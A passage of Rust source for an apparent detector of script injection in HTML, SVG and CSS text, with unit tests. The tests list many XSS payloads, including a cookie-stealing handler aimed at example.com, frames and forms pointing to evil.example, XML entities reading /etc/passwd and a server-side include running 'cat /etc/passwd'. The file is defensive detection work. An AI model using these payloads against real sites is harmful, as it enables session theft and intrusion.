        let word = &word[..word.iter().take(64).take_while(|c| c.is_ascii_alphabetic()).count()];
        let rest = &s[at + 2 + word.len()..];
        let rest = rest.trim_ascii_start();
        // The attribute may have signs behind its name, that some browsers go over.
        let rest =
            &rest[rest.iter().take(16).take_while(|c| matches!(c, b'/' | b'+' | b',' | b';' | b'(' | b'\\' | b'%' | b' ')).count()..];
        let Some(value) = rest.strip_prefix(b"=") else { return false };
        let value = value.trim_ascii_start();
        // The next argument of an address: onload=&render=1
        if value.starts_with(b"&") && memchr(b';', &value[..value.len().min(12)]).is_none() && !value.starts_with(b"&#") {
            return false;
        }
        let in_markup = markup.is_some_and(|m| m < at);
        let in_tag = first_tag.is_some_and(|tag| tag < at);
        // onload="yes", or onload=1; in a list that is not a tag
        let is_word = {
            let value = value.strip_prefix(b"\\").unwrap_or(value);
            let quote = value.first().copied().filter(|c| matches!(c, b'"' | b'\''));
            let value = if quote.is_some() { &value[1..] } else { value };
            let length = value.iter().take_while(|c| c.is_ascii_alphanumeric() || matches!(c, b'_' | b'.' | b'-' | b'+' | b'/')).count();
            match (value.get(length), quote) {
                (None, _) => true,
                (Some(next), Some(quote)) => *next == quote || *next == b'\\' && value.get(length + 1) == Some(&quote),
                // onload=alert (1) is meant to run, although a page ends the value at the blank.
                (Some(next @ (b'>' | b' ' | b'\t' | b'\n' | b'\r' | b'"' | b'\'')), None) => {
                    !(in_markup && *next == b' ' && value[length..].trim_ascii_start().starts_with(b"("))
                }
                (Some(b'&' | b',' | b';' | b'}' | b')' | b'|' | b'\\'), None) => !in_markup && length > 0 && !throws(value),
                _ => false,
            }
        };
        let known = is_known(word);
        let does = |is_one: &dyn Fn(&[u8]) -> bool| {
            effort::spend(value.len() / 8);
            // The attribute ends with its quote. Without one a page ends it at a blank, and somebody else goes on.
            match value.first() {
                Some(quote @ (b'"' | b'\'')) => is_one(&with_signs(&value[1..memchr(*quote, &value[1..]).map_or(value.len(), |n| n + 1)])),
                _ => {
                    is_one(&with_signs(value))
                        || is_one(&with_signs(
                            &value[..value.iter().position(|c| c.is_ascii_whitespace() || *c == b'>').unwrap_or(value.len())],
                        ))
                }
            }
        };
        // A button that is a link. Without the click it would send the visitor away.
        if word.eq_ignore_ascii_case(b"click") && does(&code::opens_page) {
            return false;
        }
        // Nobody knows an event with another name, so there the code has to be whole.
        if known {
            !value.is_empty() && !is_word && {
                let is_foreign = !in_tag && ends_value(&s[..at]) || end.get_or_init(|| end_of_text(s)).is_some_and(|end| end < at);
                does(&|code| code::runs_in_event(code, is_foreign))
            }
        } else {
            word.len() >= 3 && in_markup && !is_word && does(&|code| code::runs(code, Kind::Page))
        }
    })
}

/// Whether the text ends the value of an attribute that the page has begun: `lamp" title="`. A quote is left over.
fn ends_value(before: &[u8]) -> bool {
    effort::spend(before.len() / 8);
    memchr2(b'"', b'\'', before).is_some_and(|first| memchr_iter(before[first], before).count() % 2 == 1)
}

/// Where the text ends a part of the page that holds no tags, and that it has not begun itself: `</textarea><img `
fn end_of_text(s: &[u8]) -> Option<usize> {
    let names = ["textarea", "title", "style", "script", "noscript", "xmp"];
    let mut is_seen = [false; 6];
    effort::spend(s.len() / 4);
    memmem::find_iter(s, b"</").find(|at| {
        let rest = &s[at + 2..];
        let is = |name: &str| rest.len() > name.len() && rest[..name.len()].eq_ignore_ascii_case(name.as_bytes());
        let name = names.iter().zip(&mut is_seen).find(|(name, is_seen)| !**is_seen && is(name));
        name.is_some_and(|(name, is_seen)| {
            *is_seen = true;
            effort::spend(at / 4);
            !contains(&s[..*at], &format!("<{name}"))
        })
    })
}

/// With the signs in place of the names that a page has for them: parent&Tab;[&quot;open&quot;]&lpar;&rpar;
fn with_signs(s: &[u8]) -> Cow<'_, [u8]> {
    const SIGNS: [(&str, u8); 26] = [
        ("tab", b' '),
        ("newline", b' '),
        ("nbsp", b' '),
        ("excl", b'!'),
        ("quot", b'"'),
        ("num", b'#'),
        ("dollar", b'$'),
        ("percnt", b'%'),
        ("amp", b'&'),
        ("apos", b'\''),
        ("lpar", b'('),
        ("rpar", b')'),
        ("ast", b'*'),
        ("plus", b'+'),
        ("comma", b','),
        ("period", b'.'),
        ("sol", b'/'),
        ("colon", b':'),
        ("semi", b';'),
        ("lt", b'<'),
        ("equals", b'='),
        ("gt", b'>'),
        ("lsqb", b'['),
        ("rsqb", b']'),
        ("lbrack", b'['),
        ("grave", b'`'),
    ];
    if !s.contains(&b'&') || effort::spend(s.len()) {
        return Cow::Borrowed(s);
    }
    let mut plain = Vec::with_capacity(s.len());
    let mut rest = s;
    while let Some(c) = rest.first() {
        let name = if *c == b'&' { memchr(b';', &rest[..rest.len().min(10)]).map(|end| &rest[1..end]) } else { None };
        let sign = name.and_then(|name| SIGNS.iter().find(|(word, _)| name.eq_ignore_ascii_case(word.as_bytes())));
        plain.push(sign.map_or(*c, |(_, sign)| *sign));
        rest = &rest[if sign.is_some() { name.map_or(1, |name| name.len() + 2) } else { 1 }..];
    }
    Cow::Owned(plain)
}

/// `javascript:…`, and pages in `data:`
fn in_address(s: &[u8], depth: u8) -> bool {
    effort::tries(memchr_iter(b':', s)).any(|at| {
        // All of the words below end with one of these letters.
        if !s[..at].iter().rfind(|c| !matches!(c, b'\t' | b'\n' | b'\r' | b' ')).is_some_and(|c| matches!(c, b't' | b'T' | b'a' | b'A')) {
            return false;
        }
        let word = before(s, at);
        // supportsJavaScript:1 is the name of something else.
        let letters = s[..at].iter().rev().take_while(|c| c.is_ascii_alphabetic()).count();
        if letters > 10 && s[at - letters..at].to_ascii_lowercase().ends_with(b"javascript") {
            return false;
        }
        // "javascript:void(0)" is over with the quote.
        let rest = || {
            let rest = &s[at + 1..];
            let start = at - s[..at].iter().rev().take_while(|c| c.is_ascii_alphabetic()).count();
            let quote = start.checked_sub(1).map(|n| s[n]).filter(|c| matches!(c, b'"' | b'\''));
            let is_escaped = start > 1 && s[start - 2] == b'\\';
            let end = quote.and_then(|quote| memchr_iter(quote, rest).find(|n| is_escaped == (*n > 0 && rest[n - 1] == b'\\')));
            let end = end.map_or(rest.len(), |n| n - usize::from(is_escaped));
            effort::spend(end / 4);
            &rest[..end]
        };
        match &word[..] {
            word if word.ends_with(b"script") || word == b"mocha" => {
                // Only old browsers knew the others, so nobody has them for anything else.
                [&b"vbscript"[..], b"livescript", b"mocha"].iter().any(|w| word.ends_with(w))
                    // In the text of a function that nobody calls it is no address: function onclick(event){javascript:go()}
                    || word.ends_with(b"javascript") && code::runs_in_address(rest()) && !code::is_uncalled(s)
            }
            word if word.ends_with(b"data") => is_page(rest(), depth),
            _ => false,
        }
    })
}

/// The letters before the sign at `at`, small and without the blanks that browsers go over.
fn before(s: &[u8], at: usize) -> Vec<u8> {
    let mut word: Vec<u8> = s[..at]
        .iter()
        .rev()
        .filter(|c| !matches!(c, b'\t' | b'\n' | b'\r'))
        .take_while(|c| c.is_ascii_alphabetic() || **c == b' ')
        .filter(|c| **c != b' ')
        .take(24)
        .map(u8::to_ascii_lowercase)
        .collect();
    word.reverse();
    // A program that takes the word out makes javascript: of javascrscriptipt:
    if let Some(at) = memmem::find(&word, b"script")
        && at + 6 < word.len()
    {
        word.drain(at..at + 6);
    }
    word
}

/// What stands behind `data:`
fn is_page(rest: &[u8], depth: u8) -> bool {
    let comma = memchr(b',', rest);
    effort::spend(comma.unwrap_or(rest.len()) / 8);
    let Some(comma) = comma else { return false };
    let (kind, content) = (&rest[..comma], &rest[comma + 1..]);
    if !["html", "xml", "script"].iter().any(|word| contains(kind, word)) {
        return false;
    }
    let is_script = contains(kind, "script");
    let does = |text: &[u8]| acts(text, depth - 1) || is_script && code::runs(text, Kind::Page);
    if depth == 0 {
        return true;
    }
    if contains(kind, "base64") {
        let mut text = Vec::new();
        let (mut bits, mut count) = (0u32, 0);
        for c in content {
            let value = match c {
                b'A'..=b'Z' => c - b'A',
                b'a'..=b'z' => c - b'a' + 26,
                b'0'..=b'9' => c - b'0' + 52,
                b'+' | b' ' | b'-' => 62,
                b'/' | b'_' => 63,
                _ => break,
            };
            bits = bits << 6 | u32::from(value);
            count += 6;
            if count >= 8 {
                count -= 8;
                text.push((bits >> count) as u8);
            }
        }
        // Four signs are three bytes, and a picture ends long before a page does.
        effort::spend(3 * text.len());
        return does(&text);
    }
    does(content)
}

/// Styles that old browsers run or that bring other files with them.
fn in_style(s: &[u8]) -> bool {
    // width:expression(alert(1)). "I have found this expression (that is what she said)" has no property in front of it.
    let has_expression = |s: &[u8]| {
        effort::tries(memchr2_iter(b'e', b'E', s)).any(|at| {
            let Some(rest) = s[at..].get(10..).filter(|_| s[at..at + 10].eq_ignore_ascii_case(b"expression")) else { return false };
            let (before, is_joined) = (&s[..at], rest.starts_with(b"("));
            let from = before.iter().rposition(|c| matches!(c, b';' | b'{' | b'}' | b'\n')).map_or(0, |n| n + 1);
            let property = before[from..].trim_ascii_end();
            rest.trim_ascii_start().starts_with(b"(")
                && !effort::spend(property.len() / 8)
                && if is_joined { property.iter().any(|c| matches!(c, b':' | b'=')) } else { matches!(property.last(), Some(b':' | b'=')) }
        })
    };
    let read = |s: &[u8]| {
        // Two letters of each word: expression, binding, behavior, @import
        let may_be = super::has_pair(s, |a, b| {
            let (a, b) = (a | 0x20, b | 0x20);
            (a == b'x') & (b == b'p') | (a == b'b') & (b == b'i') | (a == b'e') & (b == b'h') | (a == b'@' | 0x20) & (b == b'i')
        });
        if !may_be {
            return false;
        }
        // What stands behind a word and this sign, for each place where they stand.
        let behind = |word: &'static str, sign: u8, is: &dyn Fn(&[u8]) -> bool| {
            let first = word.as_bytes()[0];
            effort::tries(memchr2_iter(first, first.to_ascii_uppercase(), s)).any(|at| {
                let rest = &s[at..];
                rest.len() > word.len()
                    && rest[..word.len()].eq_ignore_ascii_case(word.as_bytes())
                    && rest[word.len()..].trim_ascii_start().split_first().is_some_and(|(next, rest)| *next == sign && is(rest))
            })
        };
        // behavior:url(a.htc). Many pages have scroll-behavior:smooth and a picture somewhere else.
        let fetches = |rest: &[u8]| {
            let value = &rest[..rest.iter().position(|c| matches!(c, b';' | b'}')).unwrap_or(rest.len())];
            !effort::spend(value.len() / 4) && contains(value, "url")
        };
        has_expression(s)
            || behind("-moz-binding", b':', &|_| true)
            || ["behavior", "behaviour", "binding"].into_iter().any(|word| behind(word, b':', &fetches))
            || contains(s, "@import") && contains(s, "style")
    };
    if read(s) {
        return true;
    }
    if memmem::find(s, b"/*").is_none() && !s.contains(&b'\\') {
        return false;
    }
    let mut plain = Vec::with_capacity(s.len());
    let mut rest = s;
    while let Some(start) = memmem::find(rest, b"/*") {
        plain.extend_from_slice(&rest[..start]);
        let end = memmem::find(&rest[start + 2..], b"*/");
        rest = end.map_or(&b""[..], |n| &rest[start + n + 4..]);
    }
    plain.extend_from_slice(rest);
    plain.retain(|c| *c != b'\\');
    read(&plain)
}

#[cfg(test)]
mod tests {
    use super::runs;

    #[test]
    fn lets_a_drawing_have_styles_and_movement() {
        let of = |inside: &str| {
            format!(
                "<svg xmlns=\"http://www.w3.org/2000/svg\" xmlns:xlink=\"http://www.w3.org/1999/xlink\" viewBox=\"0 0 10 10\">{inside}</svg>"
            )
        };
        let path = "<path class=\"a\" d=\"M0 0h10v10z\"/>";
        let head = "<?xml version=\"1.0\" encoding=\"utf-8\"?>\n<!-- Generator: Drawing 27.0, SVG Export Plug-In . SVG Version: 6.00 Build 0)  -->\n";
        let kind = "<!DOCTYPE svg PUBLIC \"-//W3C//DTD SVG 1.1//EN\" \"http://www.w3.org/Graphics/SVG/1.1/DTD/svg11.dtd\">\n";
        let honest = [
            of(&format!("<style>.a{{fill:#000}}</style>{path}")),
            format!(
                "{head}{}",
                of(&format!("<style type=\"text/css\">\n\t.st0{{fill:url(#SVGID_1_);}}\n\t.st1{{fill:#FFFFFF;}}\n</style>\n<g>{path}</g>"))
            ),
            format!(
                "{head}{kind}{}",
                of(&format!("<defs><style type=\"text/css\"><![CDATA[ .a {{stroke:#1F1A17;}} ]]></style></defs>{path}"))
            ),
            of("<style>@font-face{font-family:A;src:url('data:font/woff2;base64,d09GMgABAAAAA')}</style><text>Hi</text>"),
            of("<style>@font-face{font-family:\"A\";src:url(\"data:font/woff2;base64,d09GMgABAAAAA\")}</style><text>Hi</text>"),
            of(
                "<defs><style class=\"style-fonts\">\n@font-face {\n font-family: \"A\";\n src: url(\"https://example.com/A.woff2\");\n}\n</style></defs>",
            ),
            of(
                "<circle cx=\"5\" cy=\"5\" r=\"1\"><animate attributeName=\"r\" begin=\"0s\" dur=\"1s\" values=\"1;5;1\" repeatCount=\"indefinite\"/></circle>",
            ),
        ];
        for text in &honest {
            assert!(!runs(text.as_bytes()) && !super::surely_runs(text.as_bytes()), "{text}");
        }
        let attacks = [
            of("<style>.a{fill:#000}</style><script>go()</script>"),
            of("<style>.a{fill:#000}</style><path onclick=\"alert(document.cookie)\"/>"),
            of("<style>@import url(https://example.com/a.css);</style>"),
            of("<style>.a{fill:url(//example.com/a.svg#b)}</style>"),
            of("<style>input[value^=a]{background:url( 'https://example.com/a')}</style>"),
            of("<style>.a{fill:u\\rl(//example.com/a.svg#b)}</style>"),
            of("<style><img src=x onerror=go()></style>"),
            of("<style>.a{fill:#000}"),
            of("<a><animate attributeName=\"href\" values=\"javascript:go()\"/><text>a</text></a>"),
            of("<a><animate attributeName=\"xlink:href\" to=\"&#106;avascript:go()\"/><text>a</text></a>"),
            of("<set attributeName=\"onmouseover\" to=\"go()\"/>"),
            of("<animate attributeName=\"r\" onbegin=\"go()\" dur=\"1s\"/>"),
            "<b>a</b><style>.a{fill:#000}</style>".into(),
        ];
        for text in &attacks {
            assert!(runs(text.as_bytes()), "{text}");
        }
    }

    #[test]
    fn finds_what_a_browser_would_run() {
        let missed = [
            "<custom\nonpointerenter=\"x='pr',y=top;x+='ompt';y[x]('a')\"style=\"position:absolute\">",
            "<script>alert(1)</script>",
            "<ScRipT 5-0*3 9/3=>alert(1)</ScRipT x=?",
            "<img src=x onerror=alert(1)>",
            "\" autofocus onfocus=alert(1) x=\"",
            "\"autof<x>ocus o<x>nfocus=alert<x>(1)//",
            "<D3/OnMouSEenTer=[2].find(prompt)>z",
            "<x onnewevent=alert(1)>",
            "(()=>{alert(1)})()",
            "function(){}\nalert(1)",
            "()=>{/*\"*/}\nalert(1);{/*\"*/}",
            "<iframe src=\"about:blank\" onload=\"alert(1)\"></iframe>",
            "<iframe src=\"about:blank\" srcdoc=\"&lt;script>alert(1)&lt;/script>\"></iframe>",
            "<iframe name=\"a\" src=\"//evil.example\"></iframe>",
            "<x ondragstart=&Tab;parent&Tab;['open']&Tab;&lpar;&rpar; draggable=True>",
            "<x onclick=\"self['wind'+'ow']['one'+'rror']=alert;throw 1;\">",
            "<body onload=;a1={x:document};;_=a1.x;_.write(1);;>",
            "<html><head><style>a{}</style></head><body><iframe src=https://example.com/></iframe><script>go()</script></body></html>",
            "<html><body><iframe srcdoc='<b>'></iframe></body></html>",
            "<iframe src=https://example.com/></iframe>",
            "<html><head><base href=//example.com/></head></html>",
            "<!DOCTYPE a [<!ENTITY b SYSTEM \"file:///etc/hosts\">]>",
            "<!DOCTYPE a SYSTEM \"https://example.com/a.dtd\">",
            "<b onclick=\"location.href='https://example.com/?'+document.cookie\">",
            "<b onclick=\"location='javascript:x()'\">",
            "<b onload=&#97lert(1)>",
            "<img src=x onerror=\"location.href='https://example.com/a'\">",
            "<b onclick=\"location.href='https://example.com/a';alert(1)\">",
            "<a href=\"javascript:alert(1)\">x</a>",
            "java\tscript:alert(1)",
            "javascript:location=name",
            "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">test</a>",
            "<div style=\"width:expr/**/ession(alert(1))\">",
            "<style>@import'http://example.com/a.css';</style>",
            "<x style=\"-moz-binding:url(http://example.com/a.xml#a)\">",
            "<x style=\"color:red;behavior:url(a.htc)\">",
            "<x style=\"beh/**/avior : u\\rl(a.htc)\">",
            "<!--#exec cmd=\"/bin/cat /etc/passwd\"-->",
            "<!DOCTYPE a [<!ENTITY b SYSTEM \"file:///etc/passwd\">]>",
            "<meta http-equiv=refresh content=0>",
            "<base href=//example.com>",
            "'-document.write(1)-'",
            "\";document.vulnerable=true;//",
            "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
            "<svg><set attributeName=href to=javascript:alert(1)>",
            "<iframe srcdoc=x>",
            "*/alert(1)/*",
            "<svg onload=;a={x:document};a.x.write(1)>",
            "<x onclick=\"1>[confirm``]\">",
            "<details\nopen\nontoggle\n=\na=prompt,a() x>",
            "<</b>script</b>>confirm()<</b>/script</b>>",
            "<IMG SRC=javascrscriptipt:prompt(1)>",
            "<SCR\u{130}PT/SRC=data:,confirm(1)>",
            "<img src=\"javas<!-- -->cript:alert(1)\">",
            "<a><![CDATA[<]]>SCRIPT<![CDATA[>]]>alert(1)</a>",
            "<input type=\"button\" action=\"confirm(1)\">",
            "<b/%25%36%66%25%36%65mouseover=alert(1)>",
            "<img src=\"livescript:[code]\">",
            "lamp\" title=\"red\" onclick=\"//\nx()//",
            "lamp' onclick='x(1)' title='",
            "<iframe src=\"https://example.com/a\" width=\"1\" onload=\"alert(1)\"></iframe>",
            "<iframe src=\"https://example.com/a\" style=\"opacity:0;width:100%\"></iframe>",
            "<iframe src=\"https://example.com/\" width=\"9\"></iframe>",
            "</textarea><img title=\"a\" src=\"b\" onerror=\"x()\">",
            "<b class='a' onclick='// a lamp\nx`red`//'>b</b>",
            "<b oncontentvisibilityautostatechange=\"/*a*/x()//b\" style=\"content-visibility:auto\">c</b>",
            "<math title='a'><a href='javascript:/*b*/x()//c'>d</a></math>",
            "a<form action=//example.com>b<input name=\"c\">",
            "<img title=a src='//evil.example/b?c=",
            "<p is=script text=go()>",
            "<svg><use xlink:href=\"//evil.example/a.svg#b\">",
            "<button formaction=https://evil.example/a>b</button>",
            "<object type=text/html><param name=url value=https://evil.example></object>",
            "<p @[a.constructor`b()`()]>c</p>",
            "<p style=\"a:expression(go())\">b</p>",
            "<script type=\"text/javascript\" type=\"application/ld+json\">go()</script>",
            "function a(){}a(alert(1))",
            "function(){}\nalert(1)",
            "x alert(1)",
            "　alert(1)",
            "'-top[`${`a`}lert`](1)-'",
        ]
        .into_iter()
        .filter(|text| !runs(text.as_bytes()));
        assert_eq!(missed.collect::<Vec<_>>(), [""; 0]);
    }

    #[test]
    fn finds_what_covers_a_page() {
        for text in [
            "<a href=//x.example style=\"position:fixed;top:0;left:0;width:100%;height:100%\">x</a>",
            "a<b <A title='>' style='Position: Fixed; inset: 0' href=//x.example>",
            "<form action=//x.example style='position:fixed;left:0;right:0;top:0;bottom:0'>",
        ] {
            assert!(super::covers(text.as_bytes()), "{text}");
        }
        for text in [
            "",
            "<",
            "<a",
            "<div style=\"position:fixed;inset:0\">x</div>",
            "<a href=\"/fixed\">position:fixed;inset:0</a>",
            "<a style=\"position:fixed;right:0;bottom:0\" href=\"#top\">Up</a>",
            "<article style='position:fixed;inset:0'>",
        ] {
            assert!(!super::covers(text.as_bytes()), "{text}");
        }
        assert!(super::covers(b"a <div style='position:fixed;inset:0'><FORM action=//x.example>"));
        assert!(!super::covers(b"a <FORM action=//x.example></form><div style='position:fixed;inset:0'>"));
    }

    /// Each frame once looked for a form behind it, which took a minute here.
    #[test]
    fn many_frames_are_read_once() {
        let start = std::time::Instant::now();
        assert!(!super::covers(&b"<div ".repeat(400_000)));
        assert!(start.elapsed().as_secs() < 10, "{:?}", start.elapsed());
    }

    #[test]
    fn knows_what_no_browser_would_run() {
        let found = [
            "This [answer](http://a.example/a/371502/44619) has a few examples with the word written in lowercase.",
            "I have found this expression (that's what she said) on the Internet translated as \"a = b\": why?",
            "What is the most appropriate expression (for a public): \"Use intention\" or \"Intention of use\"?",
            "<iframe name=\"__launchpadLocator\" style=\"display: none;\"></iframe>",
            "II(1):<iframe marginwidth=\"0\" scrolling=\"no\" frameborder=\"0\" id=\"1d\" width=\"0\" src=\"about:blank\" name=\"__pb_locator__\"></iframe>",
            "function(namePage){var is=(typeof namePage!=='undefined');try{window.ueDataLayer.reload();document.cookie='a}b'}catch(e){}}",
            "()=>{window.__gsiEarlyAbortSilent?.(\"yielded\"),I&&I(),(0,N.XB)({event:\"start\"})}",
            "<a href=\"#\" onclick=\"tabs[i]('a')\">",
            "<a href=\"#\" onclick=\"var top=5;show(top)\">",
            "",
            "html{scroll-behavior:smooth;background:url(a.png)}div{overscroll-behavior:none}",
            "javascript:void(0)",
            "javascript:void(0);",
            "javascript:;",
            "javascript:3.2.2",
            "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,*/*;q=0.8",
            "data:image/svg+xml,<svg xmlns=\"http://www.w3.org/2000/svg\" role=\"img\"><path fill=\"#fff\" d=\"M1 1L13 13\"/></svg>",
            "data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjwvc3ZnPg==",
            "data:font/woff;charset=utf-8;base64,d09GRgABAAAAAEpQABQAAAAAhjA",
            "javascript:(void)",
            "javascript: void(*);",
            "class=\"a\" onclick=\"help()\"",
            "<iframe width=\"560\" src=\"https://video.example.com/embed/a?b=c\" title=\"A film\" allowfullscreen></iframe>",
            "<div><iframe src='//maps.example.com/a' style='position:absolute;width:100%;height:100%'></iframe></div>",
            "<title>a</title><b onclick=\"help()\">b</b>",
            "<a href=\"javascript:// nothing to do\">a</a>",
            "<form action=\"https://example.com/subscribe\"><input name=\"mail\"></form>",
            "<button onclick=\"checkValidation(this)\">",
            "<body onload=\"document._l();\">",
            "'`484Dw,[JL8jE),;&lw(zM b1#4>ONXMM=*U(",
            "last line</script>",
            "<b onclick=\"location.href='https://example.com/a?b=c';\">",
            "https://example.com/api.js?onload=&render=1",
            "<html><head><base href=\"/\"></head></html>",
            "<!DOCTYPE html>\n<html><head><meta http-equiv=\"X-UA-Compatible\" content=\"IE=edge\"><style>a[b]{font-family:-apple-system}</style><link rel=icon href=/a.ico></head><body><iframe src=https://example.com/></iframe></body></html>",
            "style=display: none;",
            "style=jumbo&design.areas=[jumbo_front]",
            "f963-43de;ondwanted=2;applicableoffers=1,3,5",
            "eBstMzQkK9YP8C2T72/OnyJYw=s32-c-mo",
            "json.event.context.window.location",
            "<p>Hello <b>you</b></p><br>",
            "I am online = always, on time",
            "<BODY 0 1 2 0 3 1 1 2 2 0",
            "a < b and c > d",
            "<a class=\"button\" title=\"Read (more)\">on = off</a>",
            "onload=1;onclick=2",
            "<script type=\"application/ld+json\">{\"@type\":\"Shop\",\"name\":\"A & B\"}</script>",
            "function onclick(event){javascript:location.href='/cart/'}",
            "supportsJavaScript:1|b:=",
            "function(){for(var a,b=[],c=0;c<b;c++)b[c]=a;window.open(\"/a\",\"_blank\")}",
        ]
        .into_iter()
        .filter(|text| runs(text.as_bytes()));
        assert_eq!(found.collect::<Vec<_>>(), [""; 0]);
    }
}
